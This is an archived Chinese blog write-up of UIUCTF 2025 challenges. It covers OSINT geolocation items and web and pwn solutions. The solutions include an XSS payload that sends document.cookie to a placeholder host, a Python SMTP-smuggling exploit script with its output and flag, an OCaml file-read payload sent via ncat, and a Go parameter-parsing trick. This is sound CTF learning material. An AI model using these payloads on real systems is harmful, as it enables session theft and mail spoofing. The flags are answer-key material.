---
title: UIUCTF 2025 wp
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/uiuctf-2025-wp
published_at: '2025-08-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 前言 第二天有事，没怎么写 Ruler of the Universe ${String(value).replace('"', """)} 这地方只转义第一个”,剩下的不会转义,用两个”即可闭合 "" autofocus onfocus="fetch('<https://xx/?'>
license: 版权归原作者所有
content_hash: sha256:8a78303ee6a1178eda71990ba0d15b103d836949dee6de249dddecea76e8f508
---

> **原文标题**：UIUCTF 2025 wp
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/uiuctf-2025-wp>
> **发布日期**：2025-08-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-08-1*

更新于
*2025-07-
27*

作者
*ENOCH*

*15~20 分钟*
阅读

## 前言

第二天有事，没怎么写

## **Ruler of the Universe**

```python
${String(value).replace('"', "&quot;")}
```

这地方只转义第一个”,剩下的不会转义,用两个”即可闭合

```javascript
"" autofocus onfocus="fetch('<https://xx/?'> + document.cookie)">
```

## **park**

查背后的绿色建筑，发现是Timmermansordens hus，然后谷歌地图找到公园是**Tegnérlunden**

## **cherry_blossom**

正常搜索都会搜到樱花，但是认真看这个樱花会发现，樱花是假的

截取建筑物结构搜索，能看到[布鲁塞尔 Autoworld 博物馆 2025 年通票 --- Entrada general al museo Autoworld de Bruselas 2025](https://www.viator.com/es-MX/tours/Brussels/Brussels-Autoworld-Museum-Entrance-Ticket/d458-58025P1)

这个网站里的博物馆有完全相同的建筑结构，樱花是一次展出的道具

具体位置是Parc du Cinquantenaire 11, 1000 Bruxelles, Belgium

## **Supermassive Black Hole**

```python
smtplib._fix_eols = return_unchanged
smtplib._quote_periods = return_unchanged
```

这里让邮件内容在发送前不经过任何自动修改，让邮件可能提前结束

邮件结束标识是`\\r\\n.\\r\\n` 代码里也有相应的检测

```python
ending_count = message_data.count(b'\\r\\n.\\r\\n')
if ending_count != 1:
	raise ValueError("Bad Request")
```

但是这里可以直接用`\\n.\\r\\n`来结束邮件

然后就是构造新邮件

格式类似于

```python
MAIL FROM: leadership@blackholeticketing.com\\r\\n
RCPT TO: test\\r\\n
DATA\\r\\n
From: leadership@blackholeticketing.com\\r\\n
Subject: test\\r\\n
X-Ticket-ID: leader\\r\\n
```

这时候新的邮件的ID会是leader，用leader去查询即可

整理一下payload

```python
import requests
import time

BASE_URL = "<https://inst-1bb31567b335735e-supermassive-black-hole.chal.uiuc.tf>"
def submit_ticket():
    subject = "\\n.\\r\\nMAIL FROM: leadership@blackholeticketing.com\\r\\nRCPT TO: test\\r\\nDATA\\r\\nFrom: leadership@blackholeticketing.com\\r\\nSubject: test\\r\\nX-Ticket-ID: leader\\r\\n"
    data = {
        "subject": subject,
        "message": "testmessage"
    }
    response = requests.post(
        f"{BASE_URL}/submit_ticket",
        data=data
    )
    print(response.text)

def check_response(ticket_id):
    try:
        response = requests.get(
            f"{BASE_URL}/check_response/{ticket_id}",
            timeout=10
        )
        return response.json()
    except:
        return None

def main():
    submit_ticket()
    time.sleep(5)
    response_data = check_response("leader")
    print(response_data)

if __name__ == "__main__":
    main()
```

```python
Error: (250, b'OK')
{'body': 'X-Ticket-ID: 3794d4cd-71e9-4a19-bcac-62f3b190affd\\r\\n\\r\\ntestmessage\\r\\n', 'from': 'leadership@blackholeticketing.com', 'processed_by': 'it_bot', 'response': 'C-Suite ticket received! Will escalate immediately!\\nuiuctf{7h15_c0uld_h4v3_b33n_4_5l4ck_m355463_8091732490}', 'subject': 'test', 'timestamp': 1753517824464}
```

## **nocaml**

只使用 OCaml  自带的、无需任何额外链接的底层 C 函数

```ocaml
(*获取系统函数*)
external sys_open : string -> 'a list -> int -> int = "caml_sys_open"
external open_descriptor_in : int -> in_channel = "caml_ml_open_descriptor_in"
external open_descriptor_out : int -> out_channel = "caml_ml_open_descriptor_out"
external ml_input : in_channel -> bytes -> int -> int -> int = "caml_ml_input"
external ml_output : out_channel -> bytes -> int -> int -> unit = "caml_ml_output"
external create_bytes : int -> bytes = "caml_create_bytes"

let () =
  let in_fd = sys_open "/pwn/flag.txt" [] 0 in
  let ic = open_descriptor_in in_fd in
  let buf = create_bytes 100 in
  let bytes_read = ml_input ic buf 0 100 in
  let oc = open_descriptor_out 1 in
  let () = ml_output oc buf 0 bytes_read in
  ()
```

```shell
(echo 'external sys_open : string -> '\\''a list -> int -> int = "caml_sys_open";; external open_descriptor_in : int -> in_channel = "caml_ml_open_descriptor_in";; external open_descriptor_out : int -> out_channel = "caml_ml_open_descriptor_out";; external ml_input : in_channel -> bytes -> int -> int -> int = "caml_ml_input";; external ml_output : out_channel -> bytes -> int -> int -> unit = "caml_ml_output";; external create_bytes : int -> bytes = "caml_create_bytes";; let () = let in_fd = sys_open "/pwn/flag.txt" [] 0 in let ic = open_descriptor_in in_fd in let buf = create_bytes 100 in let bytes_read = ml_input ic buf 0 100 in let oc = open_descriptor_out 1 in let () = ml_output oc buf 0 bytes_read in ();;' | base64 -w0; echo) | ncat --no-shutdown --ssl nocaml.chal.uiuc.tf 1337
```

## **Shipping Bay**

这题刚写出来发现已经有人出了

那就放个参考文献吧

[Unexpected security footguns in Go's parsers -The Trail of Bits Blog](https://blog.trailofbits.com/2025/06/17/unexpected-security-footguns-in-gos-parsers/#case-insensitive-key-matching)

主要在于解析器的差异，go语言解析器认为`s`和`ſ`相同而且出现相同的键后面的会覆盖前面的

所以只需要发送`supply_type=others&ſupply_type=flag` 即可获得flag

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

LILCTF 2025 wp](/archives/lilctf-2025-wp)
[上一篇

Handlebars的ast语法树注入问题](/archives/Handlebars-AST-syntax-tree-injection-issue)
